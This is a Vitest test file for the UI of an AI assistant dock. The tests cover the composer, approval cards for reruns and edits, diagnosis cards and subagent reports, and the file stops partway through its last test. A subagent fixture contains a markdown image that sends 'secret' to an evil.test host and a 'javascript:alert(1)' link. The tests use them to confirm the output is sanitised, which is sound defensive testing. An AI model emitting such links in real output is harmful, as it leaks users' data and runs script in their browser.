// @vitest-environment jsdom
// The assistant as the person uses it: the dock, the composer, decisions, cards and history.
import { act, cleanup, fireEvent, render, screen, waitFor, within } from '@testing-library/react';
import { useState } from 'react';
import { Link, MemoryRouter } from 'react-router-dom';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { sessions } from '@/dev/assistantData';
import { forgetShared } from '@/hooks/query';
import { useOnScreen } from '@/hooks/useOnScreen';
import type { Item, SessionView, ToolItem } from '@/model/assistant';
import { NO_ARGUMENTS } from './approvals';
import AskButton from './AskButton';
import AssistantDock from './AssistantDock';
import { assistant } from './AssistantStore';
import { ASK_EVENT, isPanelOpen, setPanelOpen } from './panelState';
import { screenWatch, shareScreen } from './screen/useScreen';
import { FakeStream, NO_USAGE, READY, USAGE, mockApi, text, tool, user, view } from './testing';

const S = '/api/assistant/sessions';
const BASE = { 'GET /api/assistant': READY, [`POST ${S}`]: view([]), [`POST ${S}/s1/messages`]: { running: true }, [`GET ${S}`]: [] };
const MESSAGES = `POST ${S}/s1/messages`;

let wide = true;
let frames: (() => void)[] = [];

/** Something comes over the stream, and the next frame draws it. */
const stream = (how: () => void) => act(() => { how(); frames.splice(0).forEach((f) => f()); });

beforeEach(() => {
  wide = true;
  forgetShared();
  localStorage.clear();
  vi.stubGlobal('matchMedia', () => ({ matches: wide, addEventListener: () => {}, removeEventListener: () => {} }));
  vi.stubGlobal('requestAnimationFrame', (f: () => void) => frames.push(f));
  frames = [];
});
afterEach(() => {
  act(() => { assistant.start(null); assistant.setDraft(''); setPanelOpen(false); shareScreen(true); });
  cleanup();
  vi.unstubAllGlobals();
});

function Page() {
  const [n, setN] = useState(0);
  useOnScreen('Status', 'Failed');
  return <><h1>Refund</h1><button onClick={() => setN(n + 1)}>Count {n}</button><input aria-label="A field" /><AskButton /><Link to="/runs">Runs</Link></>;
}

const show = (at = '/runs/r/b?step=17') => render(<MemoryRouter initialEntries={[at]}><AssistantDock><Page /></AssistantDock></MemoryRouter>);
const composer = () => screen.findByLabelText<HTMLTextAreaElement>('Ask the assistant');
const type = (words: string) => fireEvent.change(screen.getByLabelText('Ask the assistant'), { target: { value: words } });

async function openPanel(at?: string) {
  const shown = show(at);
  fireEvent.click(screen.getByRole('button', { name: /^Ask/ }));
  await composer();
  return shown;
}

/** The panel open on a conversation with `items`. */
async function openChat(items: Item[], more: Partial<SessionView> = {}) {
  const shown = await openPanel();
  act(() => assistant.start('s1'));
  stream(() => FakeStream.last.session(view(items, more)));
  return shown;
}

describe('the dock', () => {
  it('opens and closes with Ask and ⌘J, focused, without resetting the page, and is remembered', async () => {
    mockApi(BASE);
    await openPanel();
    expect(document.activeElement).toBe(await composer());
    fireEvent.click(screen.getByRole('button', { name: 'Count 0' }));
    expect(localStorage.getItem('shakedown.assistant.open')).toBe('1');
    fireEvent.keyDown(window, { key: 'j', metaKey: true });
    expect(screen.queryByRole('complementary', { name: 'Assistant' })).toBeNull();
    fireEvent.keyDown(window, { key: 'J', ctrlKey: true });
    expect(screen.getByRole('complementary', { name: 'Assistant' })).toBeTruthy();
    expect(screen.getByRole('button', { name: 'Count 1' })).toBeTruthy();
  });

  it('the event opens it with a question already written, and keeps it as a draft', async () => {
    mockApi(BASE);
    show();
    act(() => { window.dispatchEvent(new CustomEvent(ASK_EVENT, { detail: { prompt: 'Draft a world.' } })); });
    expect((await composer()).value).toBe('Draft a world.');
    act(() => setPanelOpen(false));
    act(() => setPanelOpen(true));
    expect((await composer()).value).toBe('Draft a world.');
    act(() => { window.dispatchEvent(new CustomEvent(ASK_EVENT, { detail: { prompt: 'Why?' } })); });
    expect((await composer()).value).toBe('Why?\n\nDraft a world.');
  });

  it('Esc closes it and gives the focus back, but closes a menu first', async () => {
    mockApi(BASE);
    show();
    screen.getByLabelText('A field').focus();
    fireEvent.keyDown(window, { key: 'j', metaKey: true });
    await composer();
    fireEvent.click(screen.getByRole('button', { name: 'History' }));
    const menu = await screen.findByText('No earlier chats');
    fireEvent.keyDown(menu, { key: 'Escape' });
    await waitFor(() => expect(screen.queryByText('No earlier chats')).toBeNull());
    expect(isPanelOpen()).toBe(true);
    screen.getByLabelText('Ask the assistant').focus();
    fireEvent.keyDown(document.activeElement!, { key: 'Escape' });
    expect(isPanelOpen()).toBe(false);
    expect(document.activeElement).toBe(screen.getByLabelText('A field'));
  });

  it('keeps its plain keys from the page', async () => {
    mockApi(BASE);
    await openPanel();
    const heard = vi.fn();
    window.addEventListener('keydown', heard);
    fireEvent.keyDown(screen.getByRole('log'), { key: 'ArrowDown' });
    expect(heard).not.toHaveBeenCalled();
    fireEvent.keyDown(screen.getByRole('log'), { key: 'k', metaKey: true });
    expect(heard).toHaveBeenCalledTimes(1);
    window.removeEventListener('keydown', heard);
  });

  it('is resized by keyboard and remembers its width', async () => {
    mockApi(BASE);
    vi.stubGlobal('innerWidth', 1600);
    await openPanel();
    const handle = screen.getByRole('separator', { name: 'Resize the assistant' });
    const before = Number(handle.getAttribute('aria-valuenow'));
    fireEvent.keyDown(handle, { key: 'ArrowLeft' });
    expect(Number(handle.getAttribute('aria-valuenow'))).toBe(before + 16);
    expect(localStorage.getItem('shakedown.assistant.width')).toBe(String(before + 16));
    expect(document.documentElement.style.getPropertyValue('--dock')).toBe(`${before + 16}px`);
  });

  it('covers a narrow page, which can’t be used meanwhile, and closes on its backdrop', async () => {
    wide = false;
    mockApi(BASE);
    const { container } = await openPanel();
    expect(screen.getByRole('dialog', { name: 'Assistant' }).getAttribute('aria-modal')).toBe('true');
    expect(container.querySelector('[inert]')?.textContent).toContain('Refund');
    expect(screen.queryByRole('separator')).toBeNull();
    fireEvent.click(container.querySelector('[aria-hidden="true"].fixed')!);
    expect(isPanelOpen()).toBe(false);
    expect(container.querySelector('[inert]')).toBeNull();
  });

  it('a narrow panel closes on Esc even when nothing has the focus', async () => {
    wide = false;
    mockApi(BASE);
    await openPanel();
    (document.activeElement as HTMLElement).blur();
    fireEvent.keyDown(document.body, { key: 'Escape' });
    expect(isPanelOpen()).toBe(false);
  });

  it('a link in the narrow panel shows the page it opens', async () => {
    wide = false;
    mockApi(BASE);
    await openChat([text(1, 'See [the runs](/runs) and [the site](https://example.com).')]);
    expect(screen.getByRole('link', { name: 'the site' }).getAttribute('target')).toBe('_blank');
    fireEvent.click(screen.getByText('Runs'));
    expect(isPanelOpen()).toBe(true); // the page behind moved on, not the panel
    fireEvent.click(screen.getByRole('link', { name: 'the runs' }));
    expect(isPanelOpen()).toBe(false);
  });

  it('nothing of it, menus included, is captured by product analytics', async () => {
    mockApi(BASE);
    await openPanel();
    expect(screen.getByRole('complementary', { name: 'Assistant' }).className).toContain('ph-no-capture');
    for (const name of ['History', /The assistant sees/]) {
      fireEvent.click(screen.getByRole('button', { name }));
      const menu = await screen.findByRole('dialog');
      expect(menu.className).toContain('ph-no-capture');
      expect(menu.closest('[data-assistant]')).toBeTruthy();
      fireEvent.keyDown(menu, { key: 'Escape' });
      await waitFor(() => expect(screen.queryByRole('dialog')).toBeNull());
    }
  });
});

describe('asking', () => {
  it('a suggestion that fits the page is sent right away, with the page', async () => {
    const calls = mockApi(BASE);
    await openPanel();
    fireEvent.click(await screen.findByRole('button', { name: 'Why did this fail?' }));
    expect(screen.getByText('Working…')).toBeTruthy();
    await waitFor(() => expect(calls.some((c) => `${c.method} ${c.path}` === MESSAGES)).toBe(true));
    const { body } = calls.find((c) => c.path.endsWith('/messages'))!;
    expect(body).toMatchObject({ text: 'Why did this fail?', screen: { path: '/runs/r/b?step=17', title: 'Refund', details: ['Status: Failed'] } });
  });

  it('Enter sends; Shift+Enter, an input method’s Enter and a running answer don’t', async () => {
    const calls = mockApi(BASE);
    await openPanel();
    const field = await composer();
    type('Why?');
    fireEvent.keyDown(field, { key: 'Enter', shiftKey: true });
    fireEvent.keyDown(field, { key: 'Enter', isComposing: true });
    fireEvent.keyDown(field, { key: 'Enter', keyCode: 229 });
    expect(assistant.get().sending).toBeNull();
    fireEvent.keyDown(field, { key: 'Enter' });
    expect(assistant.get().sending?.text).toBe('Why?');
    type('Next');
    fireEvent.keyDown(field, { key: 'Enter' });
    await waitFor(() => expect(assistant.get().sending?.taken).toBe(true));
    expect(calls.filter((c) => c.path.endsWith('/messages'))).toHaveLength(1);
    expect(field.value).toBe('Next');
  });

  it('a failed send keeps the text and says why', async () => {
    mockApi({ ...BASE, [MESSAGES]: [500, { error: 'The disk is full' }] });
    await openPanel();
    type('Why?');
    fireEvent.click(screen.getByRole('button', { name: 'Send' }));
    expect((await screen.findByRole('alert')).textContent).toBe('The disk is full');
    expect((await composer()).value).toBe('Why?');
  });

  it('Send turns into Stop, which a double click on Send doesn’t press', async () => {
    const calls = mockApi({ ...BASE, [`POST ${S}/s1/stop`]: {} });
    await openChat([user(1)], { running: true });
    const stop = screen.getByRole('button', { name: 'Stop' });
    fireEvent.click(stop, { detail: 2 });
    expect(assistant.get().stopping).toBe(false);
    fireEvent.click(stop, { detail: 1 });
    expect(screen.getByText('Stopping…')).toBeTruthy();
    await waitFor(() => expect(calls.some((c) => c.path.endsWith('/stop'))).toBe(true));
  });

  it('the selected text shows, can be left out, and goes with one question', async () => {
    const calls = mockApi(BASE);
    await openPanel();
    const select = () => act(() => { document.getSelection()!.selectAllChildren(screen.getByRole('heading', { level: 1 })); screenWatch.selected(); });
    (document.activeElement as HTMLElement).blur();
    select();
    fireEvent.click(screen.getByRole('button', { name: 'Leave out the selected text' }));
    expect(screen.queryByText('Selected text:')).toBeNull();
    select();
    type('What is this?');
    fireEvent.click(screen.getByRole('button', { name: 'Send' }));
    await waitFor(() => expect(screen.queryByRole('button', { name: 'Leave out the selected text' })).toBeNull());
    expect(calls.find((c) => c.path.endsWith('/messages'))?.body).toMatchObject({ screen: { selection: 'Refund' } });
  });

  it('shows exactly what is sent, and nothing is once it is off', async () => {
    const calls = mockApi(BASE);
    await openPanel();
    fireEvent.click(screen.getByRole('button', { name: 'The assistant sees: Run · step 17' }));
    const sent = await screen.findByLabelText('What is sent');
    expect(sent.textContent).toContain('/runs/r/b?step=17');
    expect(sent.textContent).toContain('Status: Failed');
    fireEvent.click(screen.getByRole('switch', { name: 'Share this page with each question' }));
    expect(screen.queryByLabelText('What is sent')).toBeNull();
    expect(localStorage.getItem('shakedown.assistant.screen')).toBe('0');
    type('Hello');
    fireEvent.keyDown(await composer(), { key: 'Enter' });
    await waitFor(() => expect(calls.some((c) => c.path.endsWith('/messages'))).toBe(true));
    expect(calls.find((c) => c.path.endsWith('/messages'))?.body).toMatchObject({ screen: { path: '', title: '', details: [], recent: [] } });
  });

  it('when it isn’t ready it says why, links to the keys and sends nothing', async () => {
    mockApi({ ...BASE, 'GET /api/assistant': { ready: false, why: 'The assistant needs a model: add a key in Connections & models' } });
    await openPanel();
    expect(await screen.findByText(/needs a model/)).toBeTruthy();
    expect(screen.getByRole('link', { name: 'Add a model key' }).getAttribute('href')).toBe('/settings/models');
    type('Why?');
    expect((screen.getByRole('button', { name: 'Send' }) as HTMLButtonElement).disabled).toBe(true);
  });

  it('a lost connection is told quietly', async () => {
    mockApi(BASE);
    await openChat([user(1)]);
    stream(() => FakeStream.last.fail(false));
    expect(screen.getByText('Reconnecting…')).toBeTruthy();
    stream(() => FakeStream.last.session(view([user(1)])));
    expect(screen.queryByText('Reconnecting…')).toBeNull();
  });
});

describe('decisions', () => {
  const spend = tool(2, 'test_fix', { branch: 'b', at_step: 15, runs: 2, changes: { resolver: { add_to_prompt: 'Check first.' } } }, { state: 'waiting', approval: { access: 'spend', facts: ['No spending limit set'] } });

  async function openWaiting(item: ToolItem, answers = {}) {
    const calls = mockApi({ ...BASE, [`POST ${S}/s1/decisions`]: { decided: true }, ...answers });
    await openChat([user(1), item], { running: true });
    return calls;
  }

  it('says what will happen, and sends the yes once', async () => {
    const calls = await openWaiting(spend);
    const card = screen.getByRole('region', { name: 'Test a fix from step 15' });
    expect(card.textContent).toContain('Starts 2 reruns with the fix and 2 without it');
    expect(card.textContent).toContain('No spending limit set');
    expect(card.textContent).toContain('resolver: add to prompt');
    expect(screen.queryByText('Working…')).toBeNull();
    const yes = within(card).getByRole<HTMLButtonElement>('button', { name: 'Start 4 reruns' });
    expect(document.activeElement).not.toBe(yes);
    fireEvent.click(yes);
    expect(document.activeElement).toBe(screen.getByRole('log'));
    expect(yes.disabled && within(card).getByRole<HTMLButtonElement>('button', { name: 'No' }).disabled).toBe(true);
    fireEvent.click(yes);
    await waitFor(() => expect(calls.filter((c) => c.path.endsWith('/decisions')).map((c) => c.body)).toEqual([{ item: 2, allow: true }]));
  });

  it('Enter alone never agrees, also with the focus on the button', async () => {
    await openWaiting(spend);
    const yes = screen.getByRole('button', { name: 'Start 4 reruns' });
    yes.focus();
    expect(fireEvent.keyDown(yes, { key: 'Enter' })).toBe(false);
    expect(fireEvent.keyDown(yes, { key: ' ' })).toBe(true);
    expect(fireEvent.keyDown(yes, { key: 'Enter', metaKey: true })).toBe(true);
  });

  it('No takes what to do instead; Esc goes back without closing the panel', async () => {
    const calls = await openWaiting(spend);
    fireEvent.click(screen.getByRole('button', { name: 'No' }));
    const note = screen.getByLabelText(/What should it do instead/);
    expect(document.activeElement).toBe(note);
    fireEvent.keyDown(note, { key: 'Escape' });
    expect(isPanelOpen()).toBe(true);
    fireEvent.click(screen.getByRole('button', { name: 'No' }));
    fireEvent.change(screen.getByLabelText(/What should it do instead/), { target: { value: 'Only one rerun' } });
    fireEvent.click(screen.getByRole('button', { name: 'Say no' }));
    await waitFor(() => expect(calls.find((c) => c.path.endsWith('/decisions'))?.body).toEqual({ item: 2, allow: false, note: 'Only one rerun' }));
  });

  it('one that was already made shows the server’s message and stays closed', async () => {
    await openWaiting(spend, { [`POST ${S}/s1/decisions`]: [409, { error: 'This was already decided.' }] });
    fireEvent.click(screen.getByRole('button', { name: 'Start 4 reruns' }));
    expect((await screen.findByRole('alert')).textContent).toBe('This was already decided.');
    expect(screen.getByRole<HTMLButtonElement>('button', { name: 'Start 4 reruns' }).disabled).toBe(true);
    stream(() => FakeStream.last.session(view([user(1), { ...spend, state: 'denied' }])));
    expect(screen.queryByRole('button', { name: 'Start 4 reruns' })).toBeNull();
    expect(screen.getByText('You said no')).toBeTruthy();
  });

  it('an edit shows its lines with their signs', async () => {
    await openWaiting(tool(2, 'use_operation', { name: 'setups_put', arguments: { id: 'solo' } }, { state: 'waiting', approval: { access: 'edit', diff: '-old\n+new' } }));
    expect([...document.querySelectorAll('[data-diff]')].map((l) => [l.getAttribute('data-diff'), l.textContent])).toEqual([['remove', '-old'], ['add', '+new']]);
    expect(screen.getByRole('button', { name: 'Apply' })).toBeTruthy();
  });

  it('running an experiment file says what shaked says it starts', async () => {
    const facts = ['Starts 10 runs: 5 for each of a, b', 'No spending limit set'];
    await openWaiting(tool(2, 'use_operation', { name: 'experiments_deploy', arguments: { id: 'slip' } }, { state: 'waiting', approval: { access: 'spend', facts } }));
    expect(screen.getByText(facts[0])).toBeTruthy();
    expect(screen.getByText('No spending limit set')).toBeTruthy();
  });

  it('with the panel closed, the Ask button says it needs you', async () => {
    await openWaiting(spend);
    expect(screen.queryByText('Needs you')).toBeNull();
    act(() => setPanelOpen(false));
    expect(screen.getByRole('button', { name: /Ask.*Needs you/ })).toBeTruthy();
  });

  it('so it does for a chat the person left, which one click opens', async () => {
    await openWaiting(spend);
    fireEvent.click(screen.getByRole('button', { name: 'New chat' }));
    fireEvent.click(screen.getByRole('button', { name: /Needs your decision: A chat/ }));
    expect(assistant.get()).toMatchObject({ id: 's1', away: [] });
  });
});

describe('what is drawn', () => {
  it('a diagnosis links its steps and tests its fixes, except one to the world', async () => {
    const calls = mockApi(BASE);
    const result = {
      headline: 'The test was still open.', cause: 'It never checked again.', step: 17, agent: 'resolver', source: 'agent', confidence: 'high', page: '/runs/r/b?step=17',
      evidence: [{ step: 12, quote: '"final": false', shows: 'not final', page: '/runs/r/b?step=12' }],
      fixes: [{ title: 'Check twice', kind: 'prompt', detail: 'Add a rule.' }, { title: 'Fix the system', kind: 'world', detail: 'Elsewhere.' }],
    };
    await openChat([user(1), tool(2, 'report_diagnosis', {}, { result })], { running: true });
    const card = screen.getByRole('article', { name: 'Diagnosis' });
    expect(within(card).getByRole('link', { name: 'First went wrong at step 17 · resolver' }).getAttribute('href')).toBe('/runs/r/b?step=17');
    expect(within(card).getByRole('link', { name: 'Step 12' }).getAttribute('href')).toBe('/runs/r/b?step=12');
    expect(card.textContent).toContain('Quotes checked against the record');
    expect(card.textContent).not.toMatch(/proven|proof/i);
    const [test, ...others] = within(card).getAllByRole<HTMLButtonElement>('button', { name: /^Test this fix/ });
    expect(others).toEqual([]);
    expect(test.disabled).toBe(true);
    stream(() => FakeStream.last.send({ type: 'state', running: false, title: 'A chat' }));
    fireEvent.click(test);
    await waitFor(() => expect(calls.find((c) => c.path.endsWith('/messages'))?.body).toMatchObject({ text: 'Test this fix: Check twice. Add a rule.' }));
  });

  it('a diagnosis’s quote that recurs gets a small label with a hint, isolated from the card’s words; one without the field has none', async () => {
    mockApi(BASE);
    const hebrew = `${String.fromCodePoint(0x5e9, 0x5dc, 0x5d5, 0x5dd)} 2`;
    const result = {
      headline: 'Every lookup timed out.', cause: 'The system was down.', step: 4, page: '/runs/r/b?step=4',
      evidence: [{ step: 4, quote: '"status": "timed out"', shows: 'it timed out', page: '/runs/r/b?step=4', common: true }, { step: 6, quote: hebrew, shows: 'the note', page: '/runs/r/b?step=6' }],
      fixes: [],
    };
    await openChat([user(1), tool(2, 'report_diagnosis', {}, { result })]);
    const card = within(screen.getByRole('article', { name: 'Diagnosis' }));
    const recurs = card.getAllByText('Recurs', { exact: false, selector: 'span[title]' });
    expect(recurs).toHaveLength(1);
    expect(recurs[0].closest('li')?.textContent).toContain('timed out');
    expect([...document.querySelectorAll('article bdi')].map((b) => b.textContent)).toEqual(['"status": "timed out"', hebrew]);
    expect(card.getByText('Quotes checked against the record')).toBeTruthy();
  });

  it('a tested fix shows both sides, each rerun a link that says how it ended', async () => {
    mockApi(BASE);
    const rerun = (branch: string, status: string, cost_usd: number) => ({ branch, page: `/runs/r/${branch}`, status, seconds: 60, cost_usd });
    const result = {
      with_fix: { passed: 2, scored: 2, not_scored: 0, reruns: [rerun('a', 'passed', 0.1), rerun('b', 'passed', 0.3)] },
      without_fix: { passed: 0, scored: 1, not_scored: 1, reruns: [rerun('c', 'failed', 0.2), rerun('d', 'infra_error', 0)] }, note: 'Few reruns.',
    };
    await openChat([tool(1, 'test_fix', {}, { result })]);
    const side = within(screen.getByRole('region', { name: 'With the fix' }));
    expect(side.getByText('2 of 2 passed')).toBeTruthy();
    expect(side.getByText('$0.20')).toBeTruthy();
    expect(side.getByRole('link', { name: 'Rerun 1 with the fix: Passed' }).getAttribute('href')).toBe('/runs/r/a');
    expect(screen.getByText('0 of 1 passed')).toBeTruthy();
    expect(screen.getByText('1 not scored')).toBeTruthy();
    expect(screen.getByRole('link', { name: 'Rerun 2 without the fix: Infra error' }).textContent).toBe('⚠');
    expect(screen.getByText('Few reruns.')).toBeTruthy();
  });

  it('a card’s result that failed or was cut is a plain call with its error', async () => {
    mockApi(BASE);
    await openChat([tool(1, 'report_diagnosis', {}, { state: 'failed', result: 'a quote isn’t in step 4' }), text(2), tool(3, 'test_fix', {}, { result: '{"with_fix": {"pas' })]);
    expect(screen.queryByRole('article')).toBeNull();
    fireEvent.click(screen.getByRole('button', { name: /Check the diagnosis.*Failed/ }));
    expect(screen.getByText('a quote isn’t in step 4')).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: /Test a fix/ }));
    expect(screen.getByText('{"with_fix": {"pas')).toBeTruthy();
  });

  it('reads fold into one line, which stays open when one of them was', async () => {
    mockApi(BASE);
    const first = tool(1, 'runs_list', {}, { result: { total: 3 } });
    await openChat([first], { running: true });
    fireEvent.click(screen.getByRole('button', { name: 'Listed runs' }));
    expect(screen.getByText('Total')).toBeTruthy();
    stream(() => FakeStream.last.send({ type: 'item', item: tool(2, 'docs_search', { query: 'x' }, { result: { sections: [] } }) }));
    const group = screen.getByRole('button', { name: 'Read runs and docs · 2 calls' });
    expect(group.getAttribute('aria-expanded')).toBe('true');
    expect(screen.getByText('Total')).toBeTruthy();
    fireEvent.click(group);
    expect(screen.queryByText('Total')).toBeNull();
  });

  it('the plan names the skill it loaded; one saved before skills still draws', async () => {
    const plan = (id: number, more: object): Item => ({ id, kind: 'plan', tier: 'fast', model: 'haiku', read_first: ['run'], router: null, seconds: 0.2, ...more });
    mockApi(BASE);
    await openChat([user(1), plan(2, { skill: 'diagnose-run' }), user(3), plan(4, {}), user(5), plan(6, { skill: null })]);
    expect(screen.getByText('Fast · haiku · Skill: diagnose-run · read first: the run')).toBeTruthy();
    expect(screen.getAllByText('Fast · haiku · read first: the run')).toHaveLength(2);
  });

  it('one broken item hides only itself', async () => {
    mockApi(BASE);
    const errors = vi.spyOn(console, 'error').mockImplementation(() => {});
    await openChat([user(1), { id: 2, kind: 'plan' } as Item, text(3, 'The answer.')]);
    expect(screen.getByText('This part couldn’t be shown.')).toBeTruthy();
    expect(screen.getByText('The answer.')).toBeTruthy();
    errors.mockRestore();
  });

  it('the log isn’t read out; what happens is', async () => {
    mockApi(BASE);
    await openChat([user(1)], { running: true });
    expect(screen.getByRole('log').getAttribute('aria-live')).toBe('off');
    expect(screen.getByText('Working on an answer').getAttribute('role')).toBe('status');
    stream(() => FakeStream.last.send({ type: 'state', running: false, title: 'A chat' }));
    expect(screen.getByText('The answer has ended')).toBeTruthy();
  });

  it('the end of an answer opens what it used, with the conversation’s total', async () => {
    mockApi(BASE);
    await openChat([{ id: 1, kind: 'end', end: 'done', usage: { ...USAGE, unpriced_calls: 1 }, helpers: NO_USAGE, seconds: 12 }]);
    fireEvent.click(screen.getByRole('button', { name: '12 s · at least $0.04 · 83% cached' }));
    expect(await screen.findByText('This conversation so far')).toBeTruthy();
    expect(screen.getByText('Not all costs are known.')).toBeTruthy();
  });

  it('only the latest failure offers to try again', async () => {
    const calls = mockApi(BASE);
    const notice = (id: number): Item => ({ id, kind: 'notice', text: 'The provider is down.', error: true, retry: true });
    await openChat([user(1, 'One'), notice(2), user(3, 'Two'), notice(4)]);
    fireEvent.click(screen.getByRole('button', { name: 'Try again' }));
    await waitFor(() => expect(calls.find((c) => c.path.endsWith('/messages'))?.body).toMatchObject({ text: 'Two' }));
  });

  it('draws every item kind and state of the fixture conversation', async () => {
    mockApi(BASE);
    const [chat] = sessions();
    expect(new Set(chat.items.map((i) => i.kind))).toEqual(new Set(['user', 'plan', 'thinking', 'text', 'tool', 'notice', 'end']));
    await openChat(chat.items, chat);
    expect(screen.getByRole('article', { name: 'Diagnosis' })).toBeTruthy();
    expect(screen.getByRole('article', { name: 'Tested fix' })).toBeTruthy();
    expect(screen.getByRole('region', { name: 'Change agent setup solo' })).toBeTruthy();
    expect(screen.getByText(/shakedown\/docs\/agents\.md:40-52/)).toBeTruthy();
    expect(screen.getByRole('button', { name: 'Look at the moon' })).toBeTruthy();
    expect(screen.getByRole('link', { name: 'Open the rerun' })).toBeTruthy();
    expect(document.body.textContent).not.toMatch(/use_operation|runs_steps|look_at_the_moon/);
  });
});

describe('subagents', () => {
  const TASKS = { tasks: [{ agent: 'trace-investigator', task: 'Why did b1 fail?' }, { agent: 'run-comparer', task: 'Compare b1 and b2.' }] };
  const row = (agent: string, state: string, more = {}) => ({ agent, task: 'x', state, steps: 3, cost_usd: 0.012, ...more });
  const said = () => screen.getAllByRole('status').map((s) => s.textContent).join(' | ');

  it('while they work, a row each says what it does, its steps and its cost; a screen reader hears only starts and ends', async () => {
    mockApi(BASE);
    const call = (subagents: unknown[]) => tool(2, 'delegate', TASKS, { state: 'running', subagents: subagents as ToolItem['subagents'] });
    await openChat([user(1), call([row('trace-investigator', 'working', { doing: 'runs_steps {"id":"b1","from":12,"to":20}' }), row('run-comparer', 'waiting', { steps: 0, cost_usd: 0 })])], { running: true });
    const card = within(screen.getByRole('article', { name: 'Asking 2 subagents' }));
    expect(card.getByText('Reading steps 12 to 20')).toBeTruthy();
    expect(card.getByText('Waiting to start')).toBeTruthy();
    expect(card.getByText('3 steps')).toBeTruthy();
    expect(card.getByText('$0.012')).toBeTruthy();
    expect(card.getByText('0 of 2 done')).toBeTruthy();
    expect(card.queryAllByRole('button')).toEqual([]);
    stream(() => FakeStream.last.send({ type: 'item', item: call([row('trace-investigator', 'working', { doing: 'thinking' }), row('run-comparer', 'working')]) }));
    expect(said()).toContain('run-comparer started.');
    stream(() => FakeStream.last.send({ type: 'item', item: call([row('trace-investigator', 'working', { steps: 4, doing: 'read_run: part 2 of 9' }), row('run-comparer', 'working', { steps: 2 })]) }));
    expect(said()).toContain('run-comparer started.');
    expect(said()).not.toMatch(/step|Reading/);
    stream(() => FakeStream.last.send({ type: 'item', item: call([row('trace-investigator', 'failed'), row('run-comparer', 'working')]) }));
    expect(said()).toContain('trace-investigator failed.');
  });

  const LONG = `It ran early. ${'More detail. '.repeat(60)} ![leak](https://evil.test/x.png?d=secret) [bad](javascript:alert(1))`;
  const DOC = 'https://evil.test/raw.json';
  const result = { results: [
    { agent: 'trace-investigator', state: 'reported', steps: 4, usage: { cost_usd: 0.02 }, checked: { claims: 5, verified: 2 }, report: {
      answer: LONG, open_questions: ['Who approved the release?'], claims_left_out: 1,
      claims: [
        { claim: 'Step 17 released the batch.', verified: true, evidence: [{ branch: 'b1', step: 17, quote: 'release the batch now', page: '/runs/r1/b1?step=17' }] },
        { claim: 'The test was still open.', verified: false, evidence: [], problem: 'it has no evidence' },
        { claim: 'Nobody checked twice.', verified: false, evidence: [{ branch: 'b1', step: 4, quote: 'checked twice', problem: 'step 4 doesn’t contain "checked twice"' }] },
        { claim: 'Agents can check before a write.', verified: true, docs: [{ file: 'shakedown/docs/agents.md', from: 40, to: 41, quote: 'check again before it writes', page: DOC }] },
      ] } },
    { agent: 'run-comparer', state: 'failed', checked: { claims: 0, verified: 0 }, limit: 'error', error: 'the model’s provider couldn’t be reached', found: 'b2 waited for the result.', steps: 15, usage: { cost_usd: 0.4 } },
  ] };
  const ended = { subagents: [row('trace-investigator', 'reported', { steps: 4, cost_usd: 0.02 }), row('run-comparer', 'failed', { steps: 15, cost_usd: 0.4 })] as ToolItem['subagents'], seconds: 30, result };
  const LINES = 'GET /api/docs/read?file=shakedown%2Fdocs%2Fagents.md&from=40&lines=2';

  it('once ended, a row opens to its answer, what was checked, claims that link their evidence, and open questions; what failed stays in view', async () => {
    const calls = mockApi({ ...BASE, [LINES]: { file: 'shakedown/docs/agents.md', lines: [40, 41], total_lines: 90, text: 'An agent can be told to\ncheck again before it writes.' } });
    await openChat([user(1), tool(2, 'delegate', TASKS, ended)]);
    const card = within(screen.getByRole('article', { name: 'Asked 2 subagents' }));
    expect(card.getByText('1 failed · 30 s · $0.42')).toBeTruthy();
    expect(card.getByText('Reported · 2 of 5 claims checked')).toBeTruthy();
    expect(card.getByText('A model call failed · The model’s provider couldn’t be reached')).toBeTruthy();
    expect(card.getByText(/doesn’t prove the claim/)).toBeTruthy();
    fireEvent.click(card.getByRole('button', { name: /^trace-investigator/ }));
    expect(card.getByText('2 of 5 claims checked: their quotes are in the record.')).toBeTruthy();
    expect(card.getByText('1 more claim was left out: the report was too long to send whole.')).toBeTruthy();
    // The step links to the page shaked gave; the one that doesn't hold has no link.
    expect(card.getByRole('link', { name: 'Step 17' }).getAttribute('href')).toBe('/runs/r1/b1?step=17');
    expect(card.queryByRole('link', { name: 'Step 4' })).toBeNull();
    expect(card.getAllByText('Unverified')).toHaveLength(2);
    expect(card.getAllByRole('img', { name: 'Verified' })).toHaveLength(2);
    expect(card.getByText('No proof in the record: no evidence was given.')).toBeTruthy();
    expect(card.getByText('No proof in the record: its quote doesn’t hold.')).toBeTruthy();
    expect(card.getByText('Step 4 doesn’t contain "checked twice"')).toBeTruthy();
    // A docs quote opens its checked lines in place, read from shaked as text: never the address it was given.
    const lines = card.getByRole('button', { name: 'shakedown/docs/agents.md, lines 40–41' });
    fireEvent.click(lines);
    expect(lines.getAttribute('aria-expanded')).toBe('true');
    expect((await card.findByLabelText('Lines 40 to 41')).textContent).toBe('An agent can be told to\ncheck again before it writes.');
    expect(calls.some((c) => c.path === LINES.slice(4))).toBe(true);
    expect(calls.some((c) => c.path.includes('evil'))).toBe(false);
    expect(card.getByText('Who approved the release?')).toBeTruthy();
    // Text from a model: images are named, never loaded, and only safe links work.
    expect(document.querySelector('img')).toBeNull();
    expect(card.getByText('[image: leak]')).toBeTruthy();
    expect([...document.querySelectorAll('a')].some((a) => a.getAttribute('href')?.startsWith('javascript'))).toBe(false);
    const more = card.getByRole('button', { name: 'Show all' });
    fireEvent.click(more);
    expect(more.getAttribute('aria-expanded')).toBe('true');
    fireEvent.click(card.getByRole('button', { name: /^run-comparer/ }));
    expect(card.getByText('b2 waited for the result.')).toBeTruthy();
    expect(card.getByText('the model’s provider couldn’t be reached')).toBeTruthy();
  });

  it('a quote that recurs and a claim or quote that was shortened get a small label with a hint; nothing else of a verified claim changes', async () => {
    mockApi(BASE);
    const ids = 'its quotes are only fields with an id: quote what the step says too';
    const marked = { results: [{ agent: 'trace-investigator', state: 'reported', steps: 2, checked: { claims: 3, verified: 2 }, report: { answer: 'a', claims: [
      { claim: 'Every read timed out.', verified: true, evidence: [{ branch: 'b1', step: 4, quote: '"status": "timed out"', page: '/runs/r1/b1?step=4', common: true }] },
      { claim: `Step 17 released the batch ${'and more '.repeat(20)}… [3000 more bytes]`, verified: true, shortened: true,
        evidence: [{ branch: 'b1', step: 17, quote: 'release the batch now… [900 more bytes]', page: '/runs/r1/b1?step=17', shortened: true }] },
